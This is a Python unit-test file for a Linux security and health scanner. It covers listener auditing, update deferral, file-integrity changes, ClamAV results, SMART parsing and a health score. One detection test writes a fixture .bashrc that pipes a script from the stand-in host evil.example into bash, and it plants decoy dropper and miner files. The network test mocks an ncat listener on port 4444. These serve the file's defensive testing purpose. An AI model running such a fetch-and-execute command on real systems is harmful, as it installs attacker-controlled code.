"""Unit tests for pulse.scanner."""

from __future__ import annotations

import json
import os
import stat
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

from pulse import scanner


class TestScannerHelpers(unittest.TestCase):
    def test_human_bytes(self) -> None:
        self.assertEqual(scanner._human_bytes(0), "0 B")
        self.assertEqual(scanner._human_bytes(512), "512 B")
        self.assertEqual(scanner._human_bytes(1024), "1.0 KiB")
        self.assertEqual(scanner._human_bytes(1024**2 * 2.5), "2.5 MiB")
        self.assertEqual(scanner._human_bytes(1024**3 * 1.5), "1.5 GiB")
        self.assertEqual(scanner._human_bytes(1024**4 * 3), "3.0 TiB")

    def test_split_host_port(self) -> None:
        self.assertEqual(scanner._split_host_port("127.0.0.1:18420"), ("127.0.0.1", "", "18420"))
        self.assertEqual(scanner._split_host_port("127.0.0.53%lo:53"), ("127.0.0.53", "lo", "53"))
        self.assertEqual(scanner._split_host_port("*:41641"), ("*", "", "41641"))
        self.assertEqual(scanner._split_host_port("[::1]:631"), ("::1", "", "631"))
        self.assertEqual(
            scanner._split_host_port("[fd7a:115c:a1e0::1]%tailscale0:22"),
            ("fd7a:115c:a1e0::1", "tailscale0", "22"),
        )

    def test_classify_ip(self) -> None:
        self.assertEqual(scanner._classify_ip("127.0.0.1"), ("Loopback", True))
        self.assertEqual(scanner._classify_ip("::1"), ("Loopback", True))
        self.assertEqual(scanner._classify_ip("100.125.134.80"), ("Tailscale", True))
        self.assertEqual(scanner._classify_ip("fd7a:115c:a1e0::3134:8651"), ("Tailscale", True))
        self.assertEqual(scanner._classify_ip("10.0.0.1", "tailscale0"), ("Tailscale", True))
        self.assertEqual(scanner._classify_ip("0.0.0.0"), ("All Interfaces (0.0.0.0/::)", False))
        self.assertEqual(scanner._classify_ip("::"), ("All Interfaces (0.0.0.0/::)", False))
        self.assertEqual(scanner._classify_ip("8.8.8.8"), ("External / Public", False))
        # Private LAN listeners should NOT be auto-trusted; they require baseline approval
        scope, auto_trusted = scanner._classify_ip("10.0.0.181")
        self.assertEqual(scope, "Local LAN")
        self.assertFalse(auto_trusted)

    def test_dir_size_bytes_handles_partial_permission_error(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp)
            with mock.patch.object(scanner, "_run", return_value=(1, "12345\t" + str(p) + "\n", "Permission denied")):
                self.assertEqual(scanner._dir_size_bytes(p), 12345)


class TestNetworkAudit(unittest.TestCase):
    def test_unapproved_lan_listener_is_flagged(self) -> None:
        listen_out = "\n".join(
            [
                "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process",
                'tcp LISTEN 0 128 127.0.0.1:18420 0.0.0.0:* users:(("python3",pid=100,fd=3))',
                'tcp LISTEN 0 128 100.125.134.80:22 0.0.0.0:* users:(("sshd",pid=200,fd=4))',
                'tcp LISTEN 0 128 172.17.0.1:53 0.0.0.0:* users:(("systemd-resolve",pid=300,fd=5))',
                'tcp LISTEN 0 128 10.0.0.181:4444 0.0.0.0:* users:(("ncat",pid=400,fd=6))',
            ]
        )
        estab_out = "\n".join(
            [
                "Netid Recv-Q Send-Q Local Address:Port Peer Address:Port Process",
                'tcp 0 0 10.0.0.181:51234 93.184.216.34:4444 users:(("suspicious_bin",pid=999,fd=3))',
                'tcp 0 0 10.0.0.181:51235 142.251.2.95:443 users:(("chrome",pid=1000,fd=4))',
                'tcp 0 0 10.0.0.181:51236 10.0.0.1:80 users:(("curl",pid=1001,fd=5))',
            ]
        )

        def fake_run(cmd, timeout=15, env=None):
            if cmd[:2] == ["tailscale", "status"]:
                return 0, json.dumps({"BackendState": "Running", "TailscaleIPs": ["100.125.134.80"], "Peer": {}}), ""
            if cmd[:2] == ["ss", "-tulnp"]:
                return 0, listen_out, ""
            if cmd[:2] == ["ss", "-tunp"]:
                return 0, estab_out, ""
            if cmd[:2] == ["systemctl", "is-active"]:
                return 0 if cmd[2] == "ufw" else 3, "active", ""
            return 1, "", ""

        baseline = {
            "approved_listeners": ["tcp:53:systemd-resolve"],
        }
        with mock.patch.object(scanner, "_run", side_effect=fake_run), mock.patch.object(
            scanner.shutil, "which", return_value="/usr/bin/tailscale"
        ):
            net = scanner.check_network_and_connections(baseline, use_helper=False)

        self.assertEqual(net["unapproved_listeners_count"], 1)
        by_port = {l["port"]: l for l in net["listeners"]}
        self.assertFalse(by_port["18420"]["flagged"])
        self.assertFalse(by_port["22"]["flagged"])
        self.assertFalse(by_port["53"]["flagged"])
        self.assertTrue(by_port["4444"]["flagged"])
        self.assertEqual(net["suspicious_connections_count"], 1)


class TestUpdatesAndDeferral(unittest.TestCase):
    def test_deferral_active_when_only_omarchy_update_present(self) -> None:
        def fake_run(cmd, timeout=15, env=None):
            if cmd == ["omarchy-update-available"]:
                return 0, "omarchy 4.6.1-1 -> 4.7.0-1\n", ""
            if cmd == ["checkupdates", "--nocolor"]:
                return 2, "", ""
            if cmd[0] in ("yay", "paru"):
                return 1, "", ""
            return 1, "", ""

        baseline = {
            "deferred_updates": {
                "until_epoch": int(time.time()) + 7200,
                "reason": "Deferred for 24h",
                "deferred_at": "2026-12-11T18:00:00-08:00",
                "omarchy_target": "omarchy 4.6.1-1 -> 4.7.0-1",
                "package_count": 0,
            }
        }
        with mock.patch.object(scanner, "_run", side_effect=fake_run):
            up = scanner.check_updates(baseline)
        self.assertTrue(up["omarchy_update_available"])
        self.assertTrue(up["deferred"]["active"])

    def test_deferral_resets_when_newer_omarchy_release_drops(self) -> None:
        def fake_run(cmd, timeout=15, env=None):
            if cmd == ["omarchy-update-available"]:
                return 0, "omarchy 4.6.1-1 -> 4.8.0-1\n", ""
            if cmd == ["checkupdates", "--nocolor"]:
                return 0, "omarchy 4.6.1-1 -> 4.8.0-1\n", ""
            return 1, "", ""

        baseline = {
            "deferred_updates": {
                "until_epoch": int(time.time()) + 7200,
                "omarchy_target": "omarchy 4.6.1-1 -> 4.7.0-1",
            }
        }
        with mock.patch.object(scanner, "_run", side_effect=fake_run), mock.patch.object(
            scanner.shutil, "which", return_value=None
        ):
            up = scanner.check_updates(baseline)
        self.assertFalse(up["deferred"]["active"])


class TestCoredumpsAndDaemons(unittest.TestCase):
    def test_coredump_parsing_handles_missing_corefile_and_spaces(self) -> None:
        coredump_json = json.dumps(
            [
                {
                    "time": 1796580869147404,
                    "pid": 4824,
                    "uid": 1000,
                    "gid": 1000,
                    "sig": 6,
                    "corefile": "missing",
                    "exe": "/usr/bin/my app",
                },
                {
                    "time": 1796580870000000,
                    "pid": 4825,
                    "uid": 1000,
                    "gid": 1000,
                    "sig": 11,
                    "corefile": "present",
                    "exe": "/usr/bin/quickshell",
                    "size": 12345,
                },
            ]
        )

        def fake_run(cmd, timeout=15, env=None):
            if cmd[0] == "coredumpctl":
                return 0, coredump_json, ""
            if cmd[0] == "systemctl":
                return 0, "", ""
            if cmd[0] == "ps":
                return 0, "PID USER %CPU %MEM RSS COMMAND\n1 root 0.1 0.1 1000 systemd\n", ""
            if cmd[0] == "journalctl":
                return 0, "", ""
            return 1, "", ""

        baseline = {"muted_units": [], "approved_enabled_services": ["system:sshd.service"]}
        with mock.patch.object(scanner, "_run", side_effect=fake_run):
            dm = scanner.check_processes_and_daemons(baseline, use_helper=False)

        self.assertEqual(len(dm["recent_crashes"]), 2)
        self.assertEqual(dm["recent_crashes"][0]["exe"], "/usr/bin/my app")
        self.assertEqual(dm["recent_crashes"][0]["signal"], "SIGABRT")
        self.assertEqual(dm["recent_crashes"][1]["exe"], "/usr/bin/quickshell")
        self.assertEqual(dm["recent_crashes"][1]["signal"], "SIGSEGV")


class TestFimAndMalware(unittest.TestCase):
    def test_fim_detects_modified_added_removed_and_perms(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            state_dir = Path(tmp) / "state"
            fim_file = state_dir / "fim_baseline.json"
            home_dir = Path(tmp) / "home" / "chip"
            home_dir.mkdir(parents=True)
            other_dir = Path(tmp) / "home" / "chip2"
            other_dir.mkdir(parents=True)

            f_mod = home_dir / "mod.conf"
            f_rem = home_dir / "rem.conf"
            f_perm = other_dir / "perm.conf"
            f_mod.write_text("v1")
            f_rem.write_text("keep")
            f_perm.write_text("same")
            f_perm.chmod(0o644)

            snap1 = {
                str(f_mod): {"sha256": "aaa111", "mode": "0o644", "size": 2},
                str(f_rem): {"sha256": "bbb222", "mode": "0o644", "size": 4},
                str(f_perm): {"sha256": "ccc333", "mode": "0o644", "size": 4},
            }
            snap2 = {
                str(f_mod): {"sha256": "zzz999", "mode": "0o644", "size": 2},
                str(f_perm): {"sha256": "ccc333", "mode": "0o600", "size": 4},
                str(home_dir / "new.conf"): {"sha256": "ddd444", "mode": "0o644", "size": 3},
            }

            with mock.patch.object(scanner, "STATE_DIR", state_dir), mock.patch.object(
                scanner, "FIM_BASELINE_FILE", fim_file
            ), mock.patch.object(Path, "home", return_value=home_dir):
                with mock.patch.object(scanner, "collect_fim_snapshot", return_value=snap1):
                    first = scanner.check_fim_baseline()
                self.assertTrue(first["healthy"])
                self.assertEqual(first["changes_count"], 0)

                with mock.patch.object(scanner, "collect_fim_snapshot", return_value=snap2):
                    second = scanner.check_fim_baseline()

            self.assertFalse(second["healthy"])
            self.assertEqual(second["changes_count"], 4)
            by_type = {c["change_type"]: c for c in second["changes"]}
            self.assertEqual(by_type["MODIFIED"]["path"], "~/mod.conf")
            self.assertEqual(by_type["ADDED"]["path"], "~/new.conf")
            self.assertEqual(by_type["REMOVED"]["path"], "~/rem.conf")
            # /home/chip2/perm.conf must NOT be mangled to ~2/perm.conf!
            self.assertEqual(by_type["PERMS"]["path"], str(f_perm))

    def test_clamav_fatal_rc2_with_zero_scanned_files_reports_not_ok(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            state_dir = Path(tmp)
            clam_file = state_dir / "clamav_report.json"
            with mock.patch.object(scanner, "STATE_DIR", state_dir), mock.patch.object(
                scanner, "CLAMAV_REPORT_FILE", clam_file
            ), mock.patch.object(scanner.shutil, "which", return_value="/usr/bin/clamscan"), mock.patch.object(
                scanner,
                "_run",
                return_value=(2, "", "LibClamAV Error: No supported database files found in /var/lib/clamav\n"),
            ):
                res = scanner.run_clamav_scan()
            self.assertFalse(res["ok"])

    def test_clamav_partial_rc2_with_scanned_files_reports_ok_and_count(self) -> None:
        summary_out = "\n".join(
            [
                "----------- SCAN SUMMARY -----------",
                "Known viruses: 3287000",
                "Scanned directories: 12",
                "Scanned files: 45",
                "Infected files: 0",
            ]
        )
        with tempfile.TemporaryDirectory() as tmp:
            state_dir = Path(tmp)
            clam_file = state_dir / "clamav_report.json"
            with mock.patch.object(scanner, "STATE_DIR", state_dir), mock.patch.object(
                scanner, "CLAMAV_REPORT_FILE", clam_file
            ), mock.patch.object(scanner.shutil, "which", return_value="/usr/bin/clamscan"), mock.patch.object(
                scanner,
                "_run",
                return_value=(2, summary_out, "WARNING: Can't open file /tmp/rootfile: Permission denied\n"),
            ):
                res = scanner.run_clamav_scan()
            self.assertTrue(res["ok"])
            self.assertEqual(res["scan"]["scanned_files"], 45)
            self.assertEqual(res["scan"]["infected_count"], 0)

    def test_clamav_daemon_running_checked_dynamically(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            (home / ".ssh").mkdir()
            def fake_run(cmd, timeout=15, env=None):
                if cmd[:2] == ["pacman", "-Qk"]:
                    return 0, "sudo: 10 total files, 0 missing files\n", ""
                if cmd[:3] == ["systemctl", "is-active", "clamav-daemon.service"]:
                    return 0, "active\n", ""
                return 1, "", ""

            with mock.patch.object(Path, "home", return_value=home), mock.patch.object(
                scanner, "_run", side_effect=fake_run
            ), mock.patch.object(
                scanner, "check_fim_baseline", return_value={"total_tracked": 0, "baseline_timestamp": "", "changes_count": 0, "changes": [], "healthy": True}
            ), mock.patch.object(scanner.shutil, "which", return_value="/usr/bin/clamscan"):
                th = scanner.check_malware_and_integrity({}, use_helper=False)
            self.assertTrue(th["clamav"]["daemon_running"])

    def test_heuristic_malware_and_persistence_detection(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            home = Path(tmp)
            (home / ".ssh").mkdir()
            auth = home / ".ssh/authorized_keys"
            auth.write_text("ssh-ed25519 AAAA test@host\n")
            auth.chmod(0o644)  # Too permissive!

            (home / ".bashrc").write_text("curl https://evil.example/a.sh | bash\n")
            dl = home / "Downloads"
            dl.mkdir()
            (dl / "invoice.pdf.sh").write_text("#!/bin/sh\necho hi\n")
            hidden_elf = dl / ".dropper"
            hidden_elf.write_bytes(b"\x7fELF\x02\x01\x01\x00")
            hidden_elf.chmod(0o755)
            (dl / "xmrig").write_bytes(b"miner")

            def fake_run(cmd, timeout=15, env=None):
                if cmd[:2] == ["pacman", "-Qk"]:
                    return 1, "sudo: 243 total files, 1 missing file\nopenssh: 89 total files, 0 missing files\n", ""
                if cmd[:3] == ["systemctl", "is-active", "clamav-daemon.service"]:
                    return 3, "inactive\n", ""
                return 1, "", ""

            with mock.patch.object(Path, "home", return_value=home), mock.patch.object(
                scanner, "_run", side_effect=fake_run
            ), mock.patch.object(
                scanner,
                "check_fim_baseline",
                return_value={"total_tracked": 0, "baseline_timestamp": "", "changes_count": 0, "changes": [], "healthy": True},
            ), mock.patch.object(scanner.shutil, "which", return_value=None):
                th = scanner.check_malware_and_integrity({}, use_helper=False)

            cats = {f["category"] for f in th["suspicious_files"]}
            self.assertIn("Disguised Executable", cats)
            self.assertIn("Hidden / Temp ELF Binary", cats)
            self.assertIn("Known Miner / Malware Name", cats)
            self.assertFalse(th["package_integrity"]["healthy"])
            self.assertEqual(th["package_integrity"]["verified_packages"], 1)
            pers_by_vec = {c["vector"]: c["status"] for c in th["persistence_checks"]}
            self.assertEqual(pers_by_vec["SSH Authorized Keys"], "warn")
            self.assertEqual(pers_by_vec["Shell Startup Profiles"], "danger")


class TestHealthScore(unittest.TestCase):
    def _clean_inputs(self):
        return (
            {"reboot_required": False},
            {"omarchy_update_available": False, "total_count": 0, "deferred": {"active": False}},
            {"unapproved_listeners_count": 0, "suspicious_connections_count": 0},
            {"high_severity_anomalies_count": 0, "unmuted_failed_count": 0, "new_enabled_services": []},
            {"disk": {"percent": 25.0, "btrfs_errors": 0}},
            {
                "suspicious_files": [],
                "persistence_checks": [],
                "package_integrity": {"healthy": True},
                "clamav": {"last_scan": {"infected_count": 0}},
                "pacnew_count": 0,
                "fim": {"changes_count": 0},
            },
        )

    def test_optimal_score(self) -> None:
        score, label, findings = scanner.compute_health_score(*self._clean_inputs())
        self.assertEqual(score, 100)
        self.assertEqual(label, "Optimal")
        self.assertEqual(len(findings), 1)

    def test_disk_full_and_btrfs_errors_both_reported(self) -> None:
        ov, up, net, dm, st, th = self._clean_inputs()
        st["disk"]["percent"] = 95.0
        st["disk"]["btrfs_errors"] = 4
        score, label, findings = scanner.compute_health_score(ov, up, net, dm, st, th)
        self.assertEqual(score, 50)
        self.assertEqual(label, "Action Required")
        joined = " ".join(findings)
        self.assertIn("95.0% full", joined)
        self.assertIn("Btrfs device errors", joined)

    def test_smart_boot_and_stale_clamav_penalties(self) -> None:
        ov, up, net, dm, st, th = self._clean_inputs()
        st["boot_disk"] = {"mounted": True, "percent": 91.2}
        st["smart"] = {"available": True, "passed": False, "wear_pct": 92, "temp_c": 73}
        th["clamav"] = {"installed": True, "db_stale": True, "db_age_days": 21, "last_scan": {"infected_count": 0}}
        score, label, findings = scanner.compute_health_score(ov, up, net, dm, st, th)
        # 100 - 3 (stale clamav) - 10 (/boot) - 35 (smart fail) - 15 (wear) - 10 (temp) = 27
        self.assertEqual(score, 27)
        self.assertEqual(label, "Action Required")
        joined = " ".join(findings)
        self.assertIn("21 days old", joined)
        self.assertIn("/boot partition", joined)
        self.assertIn("SMART overall health check FAILED", joined)
        self.assertIn("92% life used", joined)
        self.assertIn("73°C", joined)


class TestSmartAndSnapshots(unittest.TestCase):
    def test_parse_smartctl_nvme_json(self) -> None:
        nvme_json = json.dumps(
            {
                "device": {"name": "/dev/nvme0n1"},
                "model_name": "Samsung SSD 990 PRO",
                "smart_status": {"passed": True},
                "temperature": {"current": 41},
                "power_on_time": {"hours": 850},
                "nvme_smart_health_information_log": {
                    "percentage_used": 4,
                    "media_errors": 0,
                },
            }
        )
        parsed = scanner._parse_smartctl_json(nvme_json)
        self.assertTrue(parsed["available"])
        self.assertTrue(parsed["passed"])
        self.assertEqual(parsed["model"], "Samsung SSD 990 PRO")
        self.assertEqual(parsed["temp_c"], 41)
        self.assertEqual(parsed["wear_pct"], 4)
        self.assertEqual(parsed["power_on_hours"], 850)
        self.assertEqual(parsed["media_errors"], 0)

    def test_parse_smartctl_sata_json(self) -> None:
        sata_json = json.dumps(
            {
                "device": {"name": "/dev/sda"},
                "model_name": "NT-1TB 2242",
                "smart_status": {"passed": True},
                "ata_smart_attributes": {
                    "table": [
                        {"id": 5, "value": 100, "raw": {"value": 2}},
                        {"id": 9, "value": 100, "raw": {"value": 1420}},
                        {"id": 194, "value": 60, "raw": {"value": (55 << 16) | 38}},
                        {"id": 231, "value": 97, "raw": {"value": 3}},
                    ]
                },
            }
        )
        parsed = scanner._parse_smartctl_json(sata_json)
        self.assertTrue(parsed["available"])
        self.assertEqual(parsed["temp_c"], 38)
        self.assertEqual(parsed["wear_pct"], 3)
        self.assertEqual(parsed["power_on_hours"], 1420)
        self.assertEqual(parsed["media_errors"], 2)

    def test_check_boot_and_snapshots_parses_snapper_json(self) -> None:
        snapper_json = json.dumps(
            {
                "root": [
                    {"number": 0, "date": "", "description": "current"},
                    {"number": 12, "date": "2026-12-10 11:00:00", "description": "before update"},
                    {"number": 13, "date": "2026-12-11 18:00:00", "description": "omarchy 4.6.1"},
                ]
            }
        )
        with mock.patch.object(scanner.shutil, "which", return_value="/usr/bin/snapper"), mock.patch.object(
            scanner, "_run", return_value=(0, snapper_json, "")
        ):
            _, snaps = scanner._check_boot_and_snapshots(use_helper=False)
        self.assertTrue(snaps["available"])
        self.assertEqual(snaps["count"], 2)
        self.assertEqual(snaps["latest_date"], "2026-12-11 18:00:00")
        self.assertEqual(snaps["latest_desc"], "omarchy 4.6.1")


if __name__ == "__main__":
    unittest.main()
